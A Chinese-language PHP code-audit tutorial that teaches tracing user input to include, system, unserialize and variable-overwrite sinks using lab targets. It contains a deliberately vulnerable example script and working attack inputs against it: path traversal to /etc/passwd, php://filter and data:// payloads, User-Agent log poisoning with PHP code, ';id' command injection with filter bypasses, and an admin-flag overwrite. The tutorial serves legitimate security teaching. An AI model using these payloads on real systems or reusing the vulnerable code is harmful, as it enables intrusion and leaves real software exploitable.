PHP 审计
========================================

本节导学
----------------------------------------
- 学完能做到：判断一个 PHP 项目是单一入口还是散装脚本，把某个 URL 参数一路追到 ``include``、``system``、``unserialize`` 或变量赋值上，并写出一条能发出去的验证请求。
- 前置知识：PHP 变量作用域与超全局数组（见 basic/code）、HTTP 请求与 Cookie（见 basic/web）、文件包含与命令执行的利用方式（见 vuln/fileinclude、vuln/cmdinjection）。
- 真实工作中的位置：PHP 仍是中小型系统、老旧后台、外包交付项目的常见技术栈，这类项目缺少统一框架，历史脚本与新代码混在一起，是代码审计最稳定的产出场景。

原理
----------------------------------------
漏洞的本质是"外部数据没有被改变性质，就到达了会改变系统状态的地方"。审计就是沿着数据走一遍这条路：数据从哪进（入口）、中间被谁碰过（过滤）、最后交给了谁（sink）。

类比：把它想成快递分拣。入口是快递单上的地址，谁都能写；过滤是安检机，只能查出一部分违禁品；sink 是最终拆包裹的那双手。审计要回答三件事——包裹从哪个门进来、中途过没过安检、拆包裹的人会不会照着包裹里的纸条操作。

因果链：
1. 功能需要处理用户输入：渲染页面、下载文件、调用外部程序。
2. 代码用字符串拼接把输入带进语句，而不是把输入当数据、把语句当模板。
3. PHP 大量内置函数天生具有解释执行能力：include 会执行、system 会执行、unserialize 会触发魔术方法。
4. 于是"传一个参数"就变成"执行一段代码"，而且通常发生在 Web 进程权限下。

分类与判断
----------------------------------------
按入口形态分：
- 单一入口：所有请求进 ``index.php`` 再由路由分发。判据是根目录只有一个可执行脚本，其余目录被 rewrite 挡住。
- 多入口：目录里散落几十个 ``.php``，每个都是独立入口。判据是 ``ls`` 能直接看到业务文件名。
- 框架入口：ThinkPHP、Laravel 等，入口固定，但路由与中间件决定谁能进到控制器。

按危险行为分（本章重点四类）：
- 包含：``include`` / ``require`` 的路径来自用户。判据是路径里出现了变量。
- 反序列化：``unserialize`` 的数据来自用户。判据是数据来自 Cookie、缓存、文件或请求体。
- 命令执行：``system`` 一族的参数来自用户。判据是参数里有字符串拼接。
- 变量覆盖：用户参数被直接变成变量名。判据是出现 ``extract``、``parse_str``、``$$``。

按过滤位置分：入口过滤（``auto_prepend_file`` 或框架中间件统一处理）、就地过滤（sink 前两行出现 ``intval``、``addslashes``）、无过滤（最常见，也最容易确认）。

前置知识速查
----------------------------------------
1. 超全局数组：``$_GET``、``$_POST``、``$_REQUEST``、``$_COOKIE``、``$_FILES``、``$_SERVER``。判据是能不能被外部构造，``$_SERVER['HTTP_USER_AGENT']`` 同样是输入。
2. 路径拼接：``include __DIR__ . "/view/" . $tpl . ".php"`` 里 ``$tpl`` 可控即可穿越，``php://filter`` 比 ``../`` 更稳。
3. 魔术方法：``__wakeup``、``__destruct``、``__toString``、``__call``。判据是有这些方法的类都可以当 POP 链起点。
4. 弱比较：``==`` 在 PHP 7 下 ``"0e123" == "0e456"`` 成立，用于绕过哈希校验；``===`` 不会。
5. 配置读取：``php -i`` 或 ``phpinfo()``，确认 ``disable_functions`` 与 ``open_basedir`` 决定落地后的可用手段。

环境准备
----------------------------------------
起一个可直接读源码的靶场，并准备一个本地最小靶子：

::

    docker run --rm -it -p PORT:80 vulnerables/web-dvwa     # 登录 admin/password，low 与 medium 各跑一遍
    cd vulhub/thinkphp/5-rce && docker compose up -d         # 有真实组件的漏洞环境
    php -S 0.0.0.0:PORT -t .                                 # 本地跑 Step 2 的示例代码

分步实操
----------------------------------------
Step 1：判断入口形态
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：先花十分钟确认请求是怎么进到代码里的，这一步决定后面用哪种检索方式。

::

    ls -la
    cat .htaccess
    grep -rn "RewriteRule" /etc/nginx/conf.d/

应看到：根目录只有 ``index.php`` 与 ``public/``，其余目录被 rewrite 规则 ``deny all``，说明是单一入口；看到几十个业务脚本并列则是多入口。
判读：单一入口去读分发逻辑；多入口直接 grep 找入口点，优先看 ``admin``、``install``、``api``、``test`` 这类名字。

Step 2：读路由，标出 source 与 sink
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：把下面二十行当成一个最小 MVC，逐行标注它属于"入口 / 路由 / 过滤 / sink"的哪一类。这就是后面所有追踪的模板。

::

    <?php
    // index.php —— 单一入口
    require __DIR__ . '/config.php';
    $act  = $_GET['act']  ?? 'home';
    $tpl  = $_GET['tpl']  ?? 'default';
    $cmd  = $_GET['cmd']  ?? '';
    $sort = $_GET['sort'] ?? 'id';

    switch ($act) {
        case 'show':                                   // 路由：渲染页面
            include __DIR__ . "/view/{$tpl}.php";      // sink 1：文件包含
            break;
        case 'run':                                    // 路由：网络诊断
            system("ping -c 1 " . $cmd);               // sink 2：命令执行
            break;
        case 'load':                                   // 路由：读取用户配置
            $raw = base64_decode($_COOKIE['profile']);
            $obj = unserialize($raw);                  // sink 3：反序列化
            echo $obj->render();
            break;
        case 'set':                                    // 路由：批量设置参数
            foreach ($_GET as $k => $v) { $$k = $v; }  // sink 4：变量覆盖
            if (!empty($isAdmin)) { showAdmin(); }
            break;
        case 'list':
            $sql = "SELECT * FROM item ORDER BY $sort"; // sink 5：SQL 拼接
    }

应看到：五个 sink 全在第 12 行之后，而第 4 到 7 行把外部参数赋给局部变量，中间没有任何过滤函数。
判读：这就是最典型的"零过滤 + 多 sink"结构。真实项目更啰嗦，但骨架相同——先找 ``$_GET``，再往下翻到第一个 sink，中间没有 ``intval`` 或白名单比较，就是一条候选链路。每条候选都要写成固定格式才能复现：入口（``GET act=show&tpl=xxx``）→ 中间（``$tpl`` 无过滤）→ sink（include 行号）→ 验证请求。

Step 3：文件包含与反序列化
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：包含先确认能不能读文件，再确认能不能执行代码；反序列化先确认入口，再找魔术方法。

::

    # 包含：读源码、读系统文件、代码执行、日志包含
    ?act=show&tpl=php://filter/convert.base64-encode/resource=index
    ?act=show&tpl=../../../../etc/passwd
    ?act=show&tpl=data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+
    curl -A "<?php system('id');?>" http://TARGET:PORT/      # 先让 UA 进日志
    ?act=show&tpl=../../../../var/log/apache2/access.log

    # 反序列化：找入口与 POP 链起点
    grep -rn "unserialize" --include=*.php .
    grep -rn "function __wakeup\|function __destruct\|function __toString" --include=*.php .
    php -r 'class A{public $f="shell.php";} echo base64_encode(serialize(new A));'
    curl -b "profile=PAYLOAD" "http://TARGET:PORT/index.php?act=load"

应看到：第一条返回一段 base64，解码拿到源码；第二条返回 passwd；第四条在页面里出现 ``uid=``；grep 给出入口清单与可用的魔术方法。
判读：只有伪协议成功而穿越失败，说明拼接了固定后缀 ``.php``；有入口无魔术方法则危害有限。读文件属于信息泄露，能执行才算 RCE，报告里必须分清。``__wakeup`` 的绕过随版本变化，``phar://`` 可以在没有显式 ``unserialize`` 的地方触发，审计时要一起搜。

Step 4：命令执行与变量覆盖
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：区分"拼接进 shell"与"作为参数传给程序"，前者才是命令注入；变量覆盖要看被覆盖的变量后面用在哪。

::

    grep -rnE "\b(system|exec|shell_exec|passthru|popen|proc_open)\s*\(" --include=*.php .
    grep -rnE "\bextract\s*\(|\bparse_str\s*\(|\\\$\\\$" --include=*.php .

    ?act=run&cmd=127.0.0.1;id            # 分号被过滤就换 |、$()、%0a
    ?act=set&isAdmin=1                   # 把未登录状态变成管理员视图
    ?act=set&tpl=../../../../etc/passwd  # 变量覆盖 + 包含串成一条链

应看到：``uid=`` 出现在响应的下一行；``isAdmin=1`` 后页面出现管理菜单。
判读：都不出结果时先确认原命令能跑通（``?cmd=127.0.0.1`` 有 ping 输出），再判断是过滤还是参数被当成数组。覆盖必须发生在赋值之后才有价值——先赋 ``$tpl`` 再 ``extract($_GET)``，攻击者能改掉已赋值的变量。

Step 5：配置项与运行环境
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：同样的代码换个配置，危害可能差一个等级。

::

    php -i | grep -E "disable_functions|open_basedir|allow_url_include|display_errors"
    composer audit

应看到：生产环境一般关掉一批命令函数、限定 ``open_basedir``、关闭 ``display_errors``。
判读：``display_errors=On`` 直接泄露路径与 SQL 语句；``allow_url_include=On`` 把任意包含升级成 RFI；``expose_php=On`` 泄露版本，方便对照 CVE；``session.cookie_httponly`` 与 ``session.use_strict_mode`` 关系到会话劫持与会话固定。审计结论必须写明"在什么配置下成立"。

验证与判读
----------------------------------------
成功的证据链：能读到预期文件（包含/穿越）→ 或响应多出命令输出（命令执行）→ 或目标产生预期副作用（反序列化写文件）→ 或权限状态改变（变量覆盖）。
失败时先查三件事：参数是否真的到了 sink（加一行 ``error_log`` 或看访问日志）、sink 前是否有一层没注意到的过滤、配置是否封死了手法。

审计清单
----------------------------------------
- 入口是否统一，是否存在未鉴权的遗留脚本（``install``、``test``、``phpinfo``）。
- 过滤是白名单还是黑名单，正则黑名单通常可绕。
- 上传功能的类型校验、路径拼接、重命名策略、落盘目录是否可执行。
- SQL 拼接与预编译情况，``ORDER BY``、``LIMIT`` 这类无法预编译的位置。
- 文件操作路径是否来自用户，是否有白名单或 ``basename``。
- 序列化入口与 ``composer.lock`` 的组件版本，两者合起来才判断得出可利用性。
- 日志、缓存、上传目录是否可写且能被 Web 访问——这是读文件升级为执行代码的常见跳板。

常见坑
----------------------------------------
- 只搜 ``$_GET`` 漏了 ``$_SERVER``：User-Agent 被写进日志再被包含，是很常见的实际链路。
- 看到一个 ``addslashes`` 就认为安全：它对数字型注入与 ``%00`` 场景都无效。
- 认为有框架就没漏洞：ThinkPHP 与 Laravel 的历史漏洞多在路由解析与反序列化，版本对不上照样中。
- 忽略后缀拼接：``include $tpl . ".php"`` 配上伪协议或日志包含依然能打通。
- 把"能读源码"写成"命令执行"：定级错误会让报告被打回，也影响修复优先级。

练习
----------------------------------------
1. 在 DVWA 的 File Inclusion 模块用 ``php://filter`` 读出源码，说明为什么不需要 ``allow_url_include``。
2. 给 Step 2 的示例加一层 ``intval`` 过滤，判断五个 sink 里哪几个被真正修掉。
3. 自己写一个带 ``__destruct`` 的类，构造"反序列化 → 删除任意文件"的 POP 链，说明触发时机。
4. 用 ``extract`` 覆盖 ``$tpl``，把它和文件包含组合成一条不直接控制 ``tpl`` 参数的链。
5. 给示例加基于正则的黑名单（禁止 ``../``、``system``、``php://``），写出三条仍可用的绕过请求。

小结
----------------------------------------
原理是"外部数据没变性质就到达危险函数"，判据是"入口可控 + 中间无有效过滤 + sink 有解释执行能力"，动作是"定入口 → 写链路一行 → 发一条验证请求 → 写明成立条件"。

参考链接
----------------------------------------
- `PHP Security Manual <https://www.php.net/manual/en/security.php>`_
- `OWASP Code Review Guide <https://owasp.org/www-project-code-review-guide/>`_
- `OWASP Top 10 <https://owasp.org/www-project-top-ten/>`_
- `Vulhub <https://github.com/vulhub/vulhub>`_